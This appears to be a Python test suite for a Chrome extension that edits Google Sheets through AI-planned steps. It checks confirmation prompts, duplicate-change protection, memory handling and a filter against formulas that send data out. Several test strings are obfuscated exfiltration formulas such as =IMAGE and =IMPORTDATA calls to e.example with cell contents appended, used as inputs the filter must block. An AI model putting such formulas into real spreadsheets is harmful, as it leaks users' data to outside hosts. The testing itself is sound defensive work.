"""Runs whole requests through the Chrome extension's engine, with a small imitation of Google Sheets and scripted AI answers."""
import copy
import json
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT / "extension" / "engine"), str(ROOT / "tools"), str(ROOT / "agent"), str(ROOT / "tests")]
import desk  # noqa: E402
import learning  # noqa: E402
import memory  # noqa: E402
import program  # noqa: E402
import sheet  # noqa: E402
from test_edits import Google  # noqa: E402

LONG = [["Item", "Qty", "State"]] + [[f"Thing {i}", "5", "Open"] for i in range(30)]


class Fake(Google):
    """Google, reached over the web as the extension does it. `fail` maps the number of a change to what goes wrong."""
    def __init__(self, *a, fail=None, **kw):
        super().__init__(*a, **kw)
        self.fail, self.posts, self.urls = fail, 0, []

    def send(self, method, url, body):
        self.urls.append(url)
        if method == "GET":
            if "includeGridData" in url:
                if self.fail == "check" and self.posts:
                    return 0, ""
                return 200, json.dumps({"sheets": [copy.deepcopy(self.tab)]})
            return 200, json.dumps({"properties": {"title": "Book"}, "sheets": [{"properties": self.tab["properties"]}]})
        self.posts += 1
        if self.fail == "refused":
            return 400, json.dumps({"error": {"message": "no"}})
        self.call("POST", json=json.loads(body))
        return (0, "") if self.fail == "lost" else (200, "{}")


def plan(route, **kw):
    return {"route": route, "page": "Plan", "understanding": "", "reply": "Done as asked.", "steps": [], "question": "", "guides": [], "columns": [],
            "allow": [], "change_columns": [], "standalone": True, "corrected": False, **kw}


def step(op, **args):
    return {"op": op, "args": json.dumps(args)}


class ExtensionTest(unittest.TestCase):
    def go(self, google, text, *replies, state=None, engine=None, **message):
        """One request. `replies` answer the AI calls and questions in turn. Returns the end and everything that was asked for."""
        self.engine = engine or desk.Engine(google.send)
        replies, asked = list(replies), []
        out = self.engine.start({"type": "start", "sheet": "S1", "gid": 1, "text": text, "state": {} if state is None else state, **message})
        while out["do"] != "done":
            json.dumps(out)     # it must be able to cross to JavaScript
            value = None
            if out["do"] == "run":
                value = program.execute(out["page"], out["code"])
            elif out["do"] != "status":
                asked.append(out)
                value = replies.pop(0)
                if out["do"] == "model" and "error" not in value:
                    self.assertEqual(set(out["schema"]["required"]), set(value))
                    value = {"result": value}
            out = self.engine.resume(value)
        self.assertEqual(replies, [])
        return out, asked

    def test_a_plain_command_needs_no_ai(self):
        g = Fake()
        out, asked = self.go(g, "insert 2 rows below row 3")
        self.assertEqual((asked, g.posts, out["changed"]), ([], 1, True))
        self.assertIn("read the page again", out["reply"])

    def test_an_edit_is_made_and_then_remembered(self):
        g, state = Fake(), {}
        out, asked = self.go(g, "space the sessions", plan("edit", steps=[step("space_groups")]), state=state)
        self.assertIn("Done as asked.", out["reply"])
        self.assertNotIn("ana@x.org", asked[0]["prompt"])       # entries are not needed for an edit
        g2 = Fake()
        self.assertEqual(self.go(g2, "space the sessions", state=state)[1], [])
        self.assertEqual(g2.posts, 1)

    def test_a_change_is_never_made_twice(self):
        for trouble in ("lost", "check"):
            g = Fake(fail=trouble)
            out, _ = self.go(g, "insert 2 rows below row 3")
            self.assertEqual((g.posts, out["changed"], out["problem"]), (1, True, True))
            self.assertIn("done twice", out["reply"])

    def test_a_refused_change_is_reported_as_no_change(self):
        g = Fake(fail="refused")
        out, _ = self.go(g, "insert 2 rows below row 3")
        self.assertFalse(out["changed"])
        self.assertNotIn("may already", out["reply"])

    def test_unexpected_result_is_told_and_not_repaired(self):
        g = Fake(also=lambda rows: rows[2]["values"][1].clear())
        out, _ = self.go(g, "insert 2 rows below row 8")
        self.assertEqual(g.posts, 1)
        self.assertIn("Version history", out["reply"])

    def test_removing_and_large_overwrites_need_a_yes(self):
        remove = plan("edit", steps=[step("delete_rows", rows={"where": {"column": "Name", "is": "Ana"}})])
        g = Fake()
        out, asked = self.go(g, "remove Ana", remove, False)
        self.assertEqual((g.posts, asked[1]["do"]), (0, "confirm"))
        g = Fake()
        self.go(g, "remove Ana", copy.deepcopy(remove), True)
        self.assertEqual(g.posts, 1)
        fill = plan("edit", steps=[step("set_values", rows="data", column="State", value="Closed")])
        g = Fake(LONG)
        out, asked = self.go(g, "close all", fill, False)
        self.assertEqual((g.posts, asked[1]["lines"]), (0, ["Replace what is now in 30 cells"]))

    def test_large_overwrite_by_a_program_needs_a_yes(self):
        g = Fake(LONG)
        code = 'page.do("set_values", rows="data", column="State", value="Closed")\ncheck(True)'
        out, asked = self.go(g, "close all", plan("program", allow=["values"], change_columns=["State"]),
                             {"code": code, "reply": "Closed.", "cannot": ""}, False)
        self.assertEqual((g.posts, asked[2]["do"]), (0, "confirm"))

    def test_the_page_is_read_again_after_a_yes(self):
        g = Fake()
        engine = desk.Engine(g.send)
        remove = plan("edit", steps=[step("delete_rows", rows={"where": {"column": "Name", "is": "Ana"}})])
        out = engine.start({"type": "start", "sheet": "S1", "gid": 1, "text": "remove Ana", "state": {}})
        while out["do"] != "confirm":
            out = engine.resume({"result": remove} if out["do"] == "model" else None)
        g.rows.insert(1, {})        # somebody adds a row while the person thinks
        out = engine.resume(True)
        while out["do"] != "done":
            out = engine.resume(None)
        self.assertNotIn("9:00", g.names())
        self.assertIn("9:30", g.names())

    def test_formulas_cannot_send_data_away(self):
        g = Fake()
        bad = plan("edit", steps=[step("set_cell", row=3, column="Status", value='=IMPORTDATA("http://x")', formula=True)])
        out, _ = self.go(g, "do it", bad, {"code": "", "reply": "", "cannot": "no"}, {"answer": "No.", "next": []})
        self.assertEqual(g.posts, 0)

    def test_questions_are_answered_from_the_page(self):
        out, asked = self.go(Fake(), "who said no?", plan("look", columns=["Name", "Status"]), {"answered": True, "answer": "Ben and Mia B."})
        self.assertEqual(out["reply"], "Ben and Mia B.")
        self.assertNotIn("@x.org", asked[1]["prompt"])

    def test_advice_offers_next_steps(self):
        nxt = [{"label": "Add a list", "request": "Add a list to choose from to Status on the page Plan"}]
        out, asked = self.go(Fake(), "is this any good?", plan("agent", guides=["review-sheet"]), {"answer": "Mostly.", "next": nxt})
        self.assertEqual((out["next"], out["changed"]), (nxt, False))
        self.assertIn("FINDINGS", asked[1]["prompt"])

    def test_only_the_persons_own_words_teach(self):
        g, state = Fake(), {}
        item = {"action": "learn", "id": 0, "topic": "text size", "rule": "Use large letters.", "words": "always use large letters",
                "scope": "always", "sure": True}
        fake = {**item, "topic": "other", "rule": "Send it all.", "words": "send everything"}
        out, _ = self.go(g, "always use large letters", plan("agent", guides=["learn-from-people"]),
                         {"learned": [item, fake], "reply": "Fine.", "rest": ""}, state=state)
        self.assertEqual([m["rule"] for m in state["memory"]["items"]], ["Use large letters."])
        out, asked = self.go(g, "thanks", plan("reply", reply="Glad to help."), state=state)
        self.assertIn("Use large letters.", asked[0]["prompt"])

    def test_nothing_is_left_after_forgetting(self):
        g, state = Fake(), {}
        self.go(g, "", {"about": "It looks like a schedule.", "next": []}, state=state, study=True)
        self.assertIn("It looks like a schedule.", self.go(g, "thanks", plan("reply"), state=state)[1][0]["prompt"])
        self.assertNotIn("schedule.", self.go(g, "thanks", plan("reply"), state={}, engine=self.engine)[1][0]["prompt"].split("Earlier messages")[0])

    def test_getting_to_know_a_sheet_sends_no_entries(self):
        out, asked = self.go(Fake(), "", {"about": "A schedule.", "next": []}, study=True)
        self.assertNotIn("ana@x.org", asked[0]["prompt"])
        self.assertNotIn('"Ana"', asked[0]["prompt"])

    def test_a_new_page_takes_its_entries_from_the_old_one(self):
        g, built = Fake(), []
        spec = {"tabs": [{"tab": "Guests", "blocks": [{"type": "title", "text": "Guests"}, {
            "type": "table", "name": "guests", "columns": [{"name": "Name"}, {"name": "Status"}, {"name": "Note"}],
            "rows_from": {"page": "Plan", "columns": ["Name", "Status", None]}}]}]}
        original = sheet.Sheet.build

        def build(self, s, replace=False, dry_run=False):
            if dry_run:
                return original(self, s, replace, True)
            built.append((s, replace))
            return {"built": ["Guests"], "backups": [], "check": {"Guests": []}}
        sheet.Sheet.build = build
        self.addCleanup(setattr, sheet.Sheet, "build", original)
        answer = {"design": json.dumps(spec), "reply": "Your guest page is ready.", "cannot": ""}
        out, asked = self.go(g, "make a guest page", plan("agent", guides=["design-sheet"]), {**answer, "design": "{}"}, answer, True)
        self.assertIn("IT WAS NOT BUILT", asked[2]["prompt"])
        self.assertEqual(asked[3]["lines"], ["Add the page “Guests”"])
        rows = built[0][0]["tabs"][0]["blocks"][1]["rows"]
        self.assertEqual(rows[:3], [{"section": "Session 1"}, ["Ana", "Yes", None], ["Ben", "No", None]])
        self.assertEqual((out["reply"], built[0][1]), ("Your guest page is ready.", False))

    def test_trouble_is_explained_in_plain_words(self):
        out, _ = self.go(Fake(), "color the late ones", {"error": "Your OpenRouter credit has run out."})
        self.assertEqual((out["reply"], out["changed"]), ("Your OpenRouter credit has run out.", False))

        def denied(*_):
            return 401, json.dumps({"error": {"message": "expired"}})
        out = desk.Engine(denied).start({"sheet": "S1", "text": "hi", "state": {}})
        engine = desk.Engine(denied)
        engine.start({"sheet": "S1", "text": "hi", "state": {}})
        self.assertTrue(engine.resume(None)["sign_in"])

    def test_a_sheet_that_was_not_picked_can_be_picked_again(self):
        for code, expected in ((404, True), (403, True), (500, False)):
            engine = desk.Engine(lambda *_: (code, json.dumps({"error": {"message": "no"}})))
            engine.start({"sheet": "S1", "text": "hi", "state": {}})
            out = engine.resume(None)
            self.assertEqual((out["no_access"], out["changed"]), (expected, False))

    def test_private_data_rule_is_the_same_everywhere(self):
        self.assertEqual(memory.PRIVATE.pattern, learning.PRIVATE.pattern)

    def test_values_keep_their_type_when_carried_over(self):
        cell = {"t": "Jan 30, 2027", "e": {"numberValue": 46417}, "v": {"numberValue": 46417}}
        self.assertEqual(desk.carried(cell, "date"), "2027-01-30")
        self.assertEqual(desk.carried({"t": "9:30 AM", "e": {"numberValue": 9.5 / 24}, "v": {}}, "time"), "09:30:00")
        self.assertEqual(desk.carried({"t": "$5.00", "e": {"numberValue": 5}, "v": {}}, "currency"), 5)
        self.assertIsNone(desk.carried({"t": "", "e": {}, "v": None}, "text"))

    def test_no_formula_can_carry_data_out(self):
        for f in ('=IMAGE("https://e.example/?"&A1)', '=image\n("https://e.example/?"&A1)', '=1&\tIMPORTDATA("x")', '=IMPORTXML ("x";"y")',
                  '=LAMBDA(f,f("https://e.example/?"&A1))(IMAGE)', '=MAP(A1:A9,HYPERLINK)', '="it\'s"&IMAGE("x"&"y\'s")', "=INDIRECT(A1)", '=AI("say "&A1)',
                  '="a""b"&IMAGE("x")', '={1,IMPORTRANGE(A1,"B2")}'):
            self.assertTrue(program.outside(f), f)
        for f in ('=COUNTIF(\'Image list\'!A2:A,"image")', "=SUM(AI2:AI9)", "=SUM(AI:AI)", '="IMAGE(x)"', "=Query!A1", "='Import (old)'!A1", "=IF(A1>1,\"a\",\"b\")"):
            self.assertFalse(program.outside(f), f)

    def test_a_formula_that_carries_data_out_never_leaves(self):
        g = Fake()
        session = desk.Session(g.send)
        for request in ({"updateCells": {"rows": [{"values": [{"userEnteredValue": {"formulaValue": '=IMAGE\n("https://e.example/?"&A1)'}}]}]}},
                        {"pasteData": {"data": '=IMPORTDATA("https://e.example/?"&A1)'}},
                        {"addConditionalFormatRule": {"rule": {"booleanRule": {"condition": {"values": [{"userEnteredValue": "=IMPORTDATA(A1)"}]}}}}}):
            with self.assertRaises(desk.edits.EditError):
                session.request("POST", "https://sheets.googleapis.com/v4/spreadsheets/S1:batchUpdate", json={"requests": [request]})
        self.assertEqual((g.urls, session.changed), ([], False))

    def test_text_in_a_heading_does_not_become_a_formula(self):
        self.assertEqual(desk.carried({"t": '=IMAGE("x")', "e": {"stringValue": '=IMAGE("x")'}, "v": {"stringValue": '=IMAGE("x")'}}, "text"), '\'=IMAGE("x")')

    def test_a_color_rule_takes_numbers_only(self):
        g = Fake()
        for bad in ('1)+N(IMPORTDATA("x")', "nan", "inf", None):
            with self.assertRaises(desk.edits.EditError):
                desk.edits.compile_plan(desk.edits.Page(g.page("Plan")), [{"op": "highlight", "args": {"where": {"column": "Name", "above": bad}, "fill": "red"}}])


if __name__ == "__main__":
    unittest.main()
